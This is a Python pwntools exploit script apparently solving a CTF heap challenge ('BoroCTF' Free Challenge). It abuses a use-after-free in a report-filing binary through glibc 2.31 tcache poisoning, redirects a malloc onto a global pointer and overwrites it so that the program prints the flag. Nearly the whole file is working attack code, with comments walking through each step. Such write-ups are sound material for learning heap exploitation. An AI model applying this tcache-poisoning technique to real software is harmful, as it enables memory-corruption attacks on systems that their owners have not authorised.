#!/usr/bin/env python3
# Free Challenge (BoroCTF) - UAF tcache poison -> overwrite global `report` pointer -> read target (flag)
#
# Bug: close_report() frees `report` but never NULLs it -> use-after-free.
# glibc 2.31: tcache_get zeroes the key (chunk+8) on alloc, so allocating the
# report struct directly onto `target` would zero target.file_data (the flag ptr).
# Instead we tcache-poison so that a *file_data* malloc returns &report (0x4040c0,
# the global pointer). edit_report then fgets()s our bytes into report->file_data
# == &report, overwriting the global `report` pointer with &target. A following
# read_report() then prints target.title ("flag!!!") and target.file_data (flag),
# which is left fully intact.
from pwn import *
import sys, os

context.arch = 'amd64'
context.log_level = 'info'

GLOBAL_REPORT = 0x4040c0   # `report` global (where malloc must land)
TARGET        = 0x404090   # `target` struct (title="flag!!!", file_data=flag)

REMOTE = '--remote' in sys.argv
if REMOTE:
    p = remote('k7Xm2pQw9R.boroctf.com', 62831)
else:
    # remote runs with an unbuffer.so preload (see Dockerfile); mimic locally so
    # the non-newline prompts flush and recvuntil() syncs the same way.
    env = {}
    if os.path.exists('./unbuffer.so'):
        env['LD_PRELOAD'] = os.path.abspath('./unbuffer.so')
    p = process('./filer_patched', env=env)

def menu(c):
    p.recvuntil(b'[4] - Lock away your report')
    p.recvuntil(b'\n')
    p.sendline(str(c).encode())

def edit_prompts(title, size, data):
    p.recvuntil(b'Title (7 chars): ')
    p.send(title + b'\n')
    p.recvuntil(b'What is the size of the report? ')
    p.sendline(str(size).encode())
    p.recvuntil(b'Report: ')
    p.send(data + b'\n')

def make(title, size, data):
    menu(1); edit_prompts(title, size, data)

def edit(title, size, data):
    menu(3); edit_prompts(title, size, data)

def close():
    menu(4)

# 1) make report A (report struct = 0x20 chunk, file_data = 0x20 chunk)
make(b'AA', 24, b'D')

# 2) free the report struct -> tcache[0x20]; `report` still dangles (UAF)
close()

# 3) UAF edit on the freed struct: its title overlaps the tcache fd.
#    Set fd -> &report (0x4040c0). (low bytes; high bytes already 0)
edit(p64(GLOBAL_REPORT)[:3], 24, b'BBBB')

# 4) make report B: report = malloc(0x20) pops the freed struct back,
#    then file_data = malloc(0x20) pops 0x4040c0 (the global `report` var).
#    fgets writes our 8 bytes there -> global report = &target.
make(b'TT', 24, p64(TARGET))

# 5) read_report -> prints target.title + target.file_data (the flag).
menu(2)
p.recvuntil(b"'flag!!!':\n")
flag = p.recvline().strip()
log.success('FLAG: %s' % flag.decode(errors='replace'))
print(flag.decode(errors='replace'))
